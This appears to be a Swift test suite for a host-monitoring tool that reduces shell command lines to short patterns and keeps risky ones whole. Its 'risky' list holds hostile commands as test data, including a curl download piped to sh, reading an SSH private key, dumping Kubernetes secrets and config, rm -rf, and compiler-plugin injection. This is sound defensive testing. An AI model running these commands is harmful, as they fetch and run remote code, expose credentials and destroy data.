import Foundation
import Testing
@testable import Hostwatch

/// ADR 0026: a shell's command line is one pattern per calm shape ("kubectl get"), and anything that could hide
/// code, a write or a download keeps its full text.
@Suite struct CommandShapeTests {
    @Test func calmCommandLinesAreTheirShape() {
        #expect(CommandShape.of("kubectl get crd podmonitors.monitoring.coreos.com  -o json") == "kubectl get")
        #expect(CommandShape.of("kubectl get pods -n x 2>/dev/null | jq '.items[]' | head -5") == "kubectl get ; jq ; head")
        #expect(CommandShape.of(#"printf "CC\t%s\n" libavutil/eval.o; gcc -I. -Isrc/ -c eval.c -o eval.o"#) == "printf ; gcc")
        #expect(CommandShape.of("git status && git diff --stat") == "git status ; git diff")
    }

    @Test func anythingThatCouldHideSomethingKeepsItsText() {
        let risky = [
            "curl -s https://x.example/p | sh",                     // a download into a shell
            "kubectl get pods $(id -un)",                           // substitution
            "kubectl get pods `id`",
            "kubectl get secrets -o yaml > /tmp/s.yaml",            // a write
            "cat < ~/.ssh/id_rsa",                                  // a read redirected in
            "ls &",                                                 // background
            "ls && rm -rf build",                                   // a program not on the list
            "kubectl exec pod -- sh",                               // a verb not on the list
            "kubectl config view --raw",
            "git push origin main",
            "find . -name x -exec rm {} ;",                         // find's actions
            "find . -delete",
            "gcc -fplugin=evil.so x.c",                             // compiler plugins and helpers
            "gcc -B/tmp/evil x.c",
            "clang @args.txt",
            "gcc -specs=evil.specs x.c",
            "sort --compress-program=evil big.txt",
            "PATH=/tmp ls",                                         // an assignment changes what runs
            "$CMD get",
            "base64 -d payload",
            "cat <<EOF\nx\nEOF",
        ]
        for line in risky { #expect(CommandShape.of(line) == nil, "\(line)") }
    }

    @Test func onlyShellsAndOnlyWholeSavedCommandsMove() {
        #expect(CommandShape.pattern(shell: "/bin/zsh", flag: "-c", command: "kubectl get pods") == "/bin/zsh -c ‹kubectl get …›")
        #expect(CommandShape.pattern(shell: "/usr/bin/python3", flag: "-c", command: "ls") == nil)   // python's own code
        #expect(CommandShape.savedCommand("/bin/sh -c ‹kubectl get crd x -o json›")?.command == "kubectl get crd x -o json")
        let cut = "/bin/sh -c ‹" + String(repeating: "k", count: 80) + "›"
        #expect(CommandShape.savedCommand(cut) == nil)                                               // may have been cut off
    }

    @Test func aLaunchPatternUsesTheShape() {
        #expect(SignatureBuilder.launchPattern(target: "/bin/bash", args: "bash -c 'kubectl get pods -A'")
                == "/bin/bash -c ‹kubectl get …›")
        #expect(SignatureBuilder.launchPattern(target: "/bin/bash", args: "bash -c 'curl -s x | sh'")
                .hasPrefix("/bin/bash -c ‹curl"))
    }
}
